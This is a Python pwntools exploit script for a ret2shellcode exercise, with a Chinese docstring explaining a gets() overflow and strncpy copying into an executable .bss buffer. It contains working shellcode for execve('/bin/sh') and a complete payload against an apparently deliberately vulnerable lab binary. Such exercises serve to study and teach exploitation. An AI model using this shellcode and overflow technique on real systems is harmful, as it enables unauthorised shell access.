"""ret2shellcode：把 shellcode 写到一块可执行内存，再劫持控制流跳过去。

漏洞点
    main() 先 gets(buf)（溢出），随后 strncpy(buf2, buf, 0x64)；
    checksec：NX disabled / no canary / no PIE，buf2 = 0x0804a080。

利用思路（课件打法）
    1. payload 前段放 shellcode，gets 会把它读到栈上的 buf；
    2. main 里的 strncpy 再把它复制到 .bss 的 buf2；
    3. 返回地址覆盖成 buf2，ret 之后直接在 buf2 上执行 shellcode。

本机环境差异（实测）
    直接对 ret/ret2shellcode 发起上述攻击会 SIGSEGV，原因不在 payload：
      ret/ret2shellcode 带 PT_GNU_STACK(RWE)，内核因此不会开启 READ_IMPLIES_EXEC，
      进程里 0x0804a000 那一页实际是 rw-p（/proc/<pid>/maps 可查）。
    课件里的老式二进制没有 PT_GNU_STACK，内核会打开 READ_IMPLIES_EXEC，
    .bss 随之变成 rwx，课件的 buf2 打法才成立。
    所以这里默认在 .cache/ 生成一份「去掉 PT_GNU_STACK」的等价副本用于演示
    （原二进制保持不变）；加 --raw 则直接打原文件，可复现 SIGSEGV。

注意
    strncpy 只复制 0x64 = 100 字节就停，所以 shellcode 必须放在最前面，
    且 shellcode 中不能出现 \\x00（会被当成字符串结束而截断）。
    栈偏移同 ret2text：0x6c + 4 = 0x70。
"""

from __future__ import annotations

from pwn import asm, log, p32, shellcraft

from ..common import RET_DIR, finish, legacy_execstack_copy, start

OFFSET = 0x70
BUF2 = 0x0804A080
MAX_COPY = 0x64  # main 中 strncpy 的长度参数

# 23 字节的经典 execve("/bin/sh", 0, 0)，不含 \x00，作为 shellcraft 的兜底
CLASSIC = bytes.fromhex("31c050682f2f7368682f62696e89e3505389e1b00b31d2cd80")


def shellcode() -> bytes:
    sc = asm(shellcraft.i386.linux.sh())
    if b"\x00" in sc:  # strncpy 遇到 \x00 会截断
        sc = CLASSIC
    assert b"\x00" not in sc and len(sc) <= MAX_COPY
    return sc


def payload() -> bytes:
    return shellcode().ljust(OFFSET, b"\x90") + p32(BUF2)


def main(commands: list[str] | None = None, raw: bool = False) -> None:
    if raw:
        log.warning("对原始 ret/ret2shellcode 发起攻击：本机 .bss 为 rw-p，预期 SIGSEGV")
        binary = RET_DIR / "ret2shellcode"
    else:
        binary = legacy_execstack_copy("ret2shellcode")

    io = start("ret2shellcode", path=binary)
    io.recvuntil(b"No system for you this time !!!\n")
    io.sendline(payload())
    finish(io, commands)
